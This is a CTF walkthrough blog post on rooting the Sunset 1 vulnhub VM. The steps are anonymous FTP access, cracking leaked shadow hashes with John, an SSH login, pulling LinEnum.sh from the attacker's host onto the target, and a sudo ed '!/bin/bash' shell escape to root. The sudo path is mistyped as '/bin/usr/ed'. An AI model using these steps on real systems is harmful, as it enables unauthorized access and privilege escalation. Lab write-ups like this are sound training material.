---
title: "Sunset Done Right! A Walkthrough..."
date: 2019-08-04
categories: 
  - "ctf"
tags: 
  - "bash"
  - "boot-to-root"
  - "ftp"
  - "geek"
  - "gnu-ed"
  - "hacking"
  - "kali"
  - "kernel"
  - "linenum"
  - "linenum-sh"
  - "linux"
  - "netdiscover"
  - "nmap"
  - "ssh"
  - "sunset"
  - "terminal"
  - "virtual-machine"
  - "vulnerability"
  - "vulnhub"
cover:
  image: "images/wp_20160412_19_09_30_pro.jpg"
---

 

Sunset 1 recently popped up on vulnhub without much information related to its difficulty etc. So I decided to take a look and well that turned into an hour of fun and pawning.

The setup is simple, download the zip extract the ova and load into virtualbox. Turn on the vm and lets begin.

1) As always the first step is to find the ip address of this machine, i use netdiscover:

```
netdiscover -i vboxnet0 -r 192.168.56.1/24
```

2) The machine is at 192.168.56.101.

3) Now comes the nmap scan:

```
nmap -sC -sV -oA sunset -p- 192.168.56.101
```

It shows

```
pyftpdlib 1.5.5 on port 21 anonymous login enabled
openssh (p 2.0) on port 22 Not Vulnerable to Heartbleed

```

4) Next up is checking the ftp server. Login using anonymous/anonymous and we can see a file named backup created by root. Looks interesting so

```
get backup

```

5) Running "**file backup**" reveals a ASCII text file so we cat backup and really? Credentials?? This early ?  The file contains username password hash pair as used in linux shadow file. Here is how it looks

```
CREDENTIALS:
office:$6$$9ZYTy.VI0M7cG9tVcPl.QZZi2XHOUZ9hLsiCr/avWTajSPHqws7.75I9ZjP4HwLN3Gvio5To4gjBdeDGzhq.X.
datacenter:$6$$3QW/J4OlV3naFDbhuksxRXLrkR6iKo4gh.Zx1RfZC2OINKMiJ/6Ffyl33OFtBvCI7S4N1b8vlDylF2hG2N0NN/
sky:$6$$Ny8IwgIPYq5pHGZqyIXmoVRRmWydH7u2JbaTo.H2kNG7hFtR.pZb94.HjeTK1MLyBxw8PUeyzJszcwfH0qepG0
sunset:$6$406THujdibTNu./R$NzquK0QRsbAUUSrHcpR2QrrlU3fA/SJo7sPDPbP3xcCR/lpbgMXS67Y27KtgLZAcJq9KZpEKEqBHFLzFSZ9bo/
space:$6$$4NccGQWPfiyfGKHgyhJBgiadOlP/FM4.Qwl1yIWP28ABx.YuOsiRaiKKU.4A1HKs9XLXtq8qFuC3W6SCE4Ltx/

```

6) So we remove the rest of the useless stuff from the file save the file as crackcreds.txt and pass it on to john:

```
john -wordlist:/usr/share/wordlists/rockyou.txt crackcreds.txt
```

It gives out passwords for these two, the rest were taking too much time so I skipped them.

```
cheer14 sunset
sky sky

```

7) We ssh using sunset as login and cheer14 as password

```
ssh sunset@192.168.56.101 -p 22
```

8) ls and you will find a user.txt containing the user flag. The next thing is to check if the user named sky exists and according to /etc/passwd it doesn't.

9) Let us start enumeration for privilege escalation i love [LinEnum.sh](https://github.com/rebootuser/LinEnum), it is small easy to download and edit according to your need.

```
wget https://raw.githubusercontent.com/rebootuser/LinEnum/master/LinEnum.sh
```

will download it into your working folder where you can start a simple python http server as shown

```
python -m SimpleHTTPServer 8080
```

followed by

```
wget http://192.168.56.1:8080/LinEnum.sh && chmod 777 LinEnum.sh
```

to download it onto the target machine and make it world executable (beware, 777 is a bad practice).

10) Run it

```
./LinEnum.sh
```

go through it's output carefully, you'll have a lot to read. Keep in mind all the things that seem out of place and target them. But in this case the actual **point of privesc would be the ability to sudo /usr/bin/ed without supplying any password**.

**Background On ed**: ed is a line based basic minimal text editor which on launch looks like something that's stuck. you get empty line and a blinking cursor. entering **"p" prints the line you are on** and **"n" prints its line number**. Entering any number will take you to that line and entering **"c" will let you change that line**, when done changing you'll need to enter **"." to inform it that editing is complete**. To **save you need to enter "w"**.

11) But here you don't need to know anything at all. You need to start it with sudo

```
sudo /bin/usr/ed
```

and then enter

```
!/bin/bash
```

this will spawn a root shell into ed using which you can cd into /root/ and read root flag. As to why this happens, if you take a look at GNU ed's manual page and head over to [shell escape command](https://www.gnu.org/software/ed/manual/ed_manual.html#shell-escape-command) section you will see that if an input is prefixed with "!" then it is executed using "sh" shell. Clearly "!/bin/bash" would invoke bash shell.

12) As is my tradition I then change the root password to 12345678 using passwd in the root shell.
